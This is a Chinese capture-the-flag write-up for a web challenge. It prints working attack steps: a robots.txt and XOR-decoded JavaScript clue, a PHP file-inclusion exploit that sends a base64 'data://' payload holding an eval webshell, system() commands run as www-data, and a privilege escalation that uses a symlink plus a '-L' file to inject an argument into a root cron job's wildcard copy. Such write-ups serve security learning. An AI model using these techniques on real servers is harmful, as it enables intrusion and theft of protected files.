---
title: 术之尽头
categories:
  - 2026极客
  - Web
tags:
  - 文件包含
  - data伪协议
  - 软链接
  - 定时任务
description: web 困难
abbrlink: 3b4342ce
date: 2026-12-20 18:40:00
---

<!-- more -->

## 1. 信息收集

- 观察页面四张图片，什么也没有，查看源码
- 源码中四个链接是图片文件被引用了一下
- 第一个文件 `/assets/css/style.css` 是这个网页的展示格式，从 `.robots-page` 可以看出网站做了相关 robots 的样式并且有内容，所以可能要去 robots 相关目录下面寻找下一步的线索
- `.forbidden` 有自定义的禁止访问界面，`/flllaaag.php` 被拦时返回 403 并显示“此路不通”（不存在的路径是正常 404，dirsearch 扫状态码仍有效）
- 访问 `robots.txt`，`Disallow` 的路径是 `/flllaaag.php`，`User-agent` 是通配符 `*`，去尝试访问

![直接访问被拦截](01-access-blocked.png)

## 2. 控制台线索

- 继续查看 `robots.txt` 的源码，它是 HTML 页面，里面引用了 `/assets/robots.min.js`，把源码抓下来放到本地看
- 是用 `k=17` 跟一个数组做异或运算并 ASCII 解码回字符，第一条 `console.log` 打印“需看得开，需放得开。”，第二条才把结果打到浏览器控制台

![异或解码源码](02-xor-source.png)

- 打开控制台看到新的线索 `/truueechallenge.php`，访问此文件

![robots.txt 与控制台线索](03-console-clue.png)

## 3. 文件包含

- 不传 `file` 时直接 `highlight_file` 高亮源码，并提示 `Please include your file.`，存在文件包含漏洞
- php 的 nowdoc 写法 `<<<'PHP'` 开始一个 nowdoc 字符串，中间内容原样作为字符串，不解析其中变量，以 `PHP` 结束
- nowdoc 里是一句话木马 `<?php @eval($_POST['cmd']); ?>`，`trim` 去掉末尾换行后赋给 `$cmd`

![文件包含源码与 nowdoc 校验](04-nowdoc-check.png)

- URL 里的 `+` 会被 PHP 解析成空格，所以对 `file` 先用 `str_replace(' ', '+', ...)` 换回来，再用 `substr($file, 25)` 跳过前 25 个字符（`data://text/plain;base64,` 正好 25 位），base64 解码后跟 `$cmd` 不一样就 `die("blocked")`
- 传的是参数，没有往文件里写的函数，`include` 的也是我们的参数，所以用 `data` 伪协议：`file=data://text/plain;base64,PD9waHAgQGV2YWwoJF9QT1NUWydjbWQnXSk7ID8+`，POST `cmd=system('whoami');`
- HTTP 下带 `data://` 的请求会直接被重置连接（不是火绒，关了也一样），换 HTTPS 才成功
- 执行 `whoami` 发现当前是 `www-data` 最低权限，再 `ls ../` 目录穿越收集信息

![data 伪协议与 whoami](05-whoami-lowpriv.png)

## 4. 找 flag

- 逐个遍历费时，先看启动配置 `start.sh` 和环境变量：`cmd=system('cat /start.sh; env; ls -la /tmp /root /home /var/www/html 2>/dev/null');`
- 在回显里直接找 flag 相关的信息，最终在 `/tmp` 下发现了 flag，权限是 `root root 700`，直接 `cat` 被拒绝，所以接下来需要提权

![start.sh、环境变量与目录回显](06-find-flag-in-tmp.png)

![ls -la /tmp](07-tmp-flag-perm.png)

![ls -la /tmp 回显](08-tmp-flag-output.png)

- 把 `/tmp` 跟 `/var/www/html` 的目录拉下来看：对 `/tmp/flag` 没有读写权限，但对 `primary`（777）有完整读写权限，突破口是 `primary`

![var/www/html 目录权限](09-file-permission.png)

- `start.sh` 中藏着后台定时任务：系统以 root 身份每隔 5 秒把 `primary` 里的文件复制到公开目录 `marstream` 并放开权限

![定时任务：创建目录与权限](10-startsh-dirs.png)

![定时任务：循环复制](11-startsh-loop.png)

## 5. 软链接提权

- 在 `primary` 里建软链接和 `-L` 文件

![创建软链接和 -L 文件](12-symlink-created.png)

- `ln -sf /tmp/flag /var/www/html/primary/zzflag` 创建软链接，类似快捷方式，指向目标文件 `/tmp/flag`，`-f` 强制覆盖
- `touch /var/www/html/primary/-L` 创建空文件 `-L`，为了让后面 `cp -P *` 通配符展开时把它当成 `cp` 的参数
- `ls -la /var/www/html/primary` 最终检查文件是否建好
- `-P`（大写）复制时不跟随软链接，但用了通配符 `*`，Linux 会把通配符展开成目录里的所有文件名并按字母排序，所以 `-L` 会排在 `zzflag` 前面，实际命令变成 `cp -P -L zzflag /var/www/html/marstream/`
- `-L` 代表强制跟随软链接，跟前面的 `-P` 冲突，后面的条件覆盖前面的，软链接被跟随，`/tmp/flag` 的内容复制过去
- 等待最多 5 秒定时任务触发，`cat /var/www/html/marstream/zzflag` 读取复制出来的文件，其中就有 flag

![拿到 flag](13-flag-via-symlink.png)

`SYC{8e2d7f7e-5e19-4076-8304-8445ed3b8a17}`
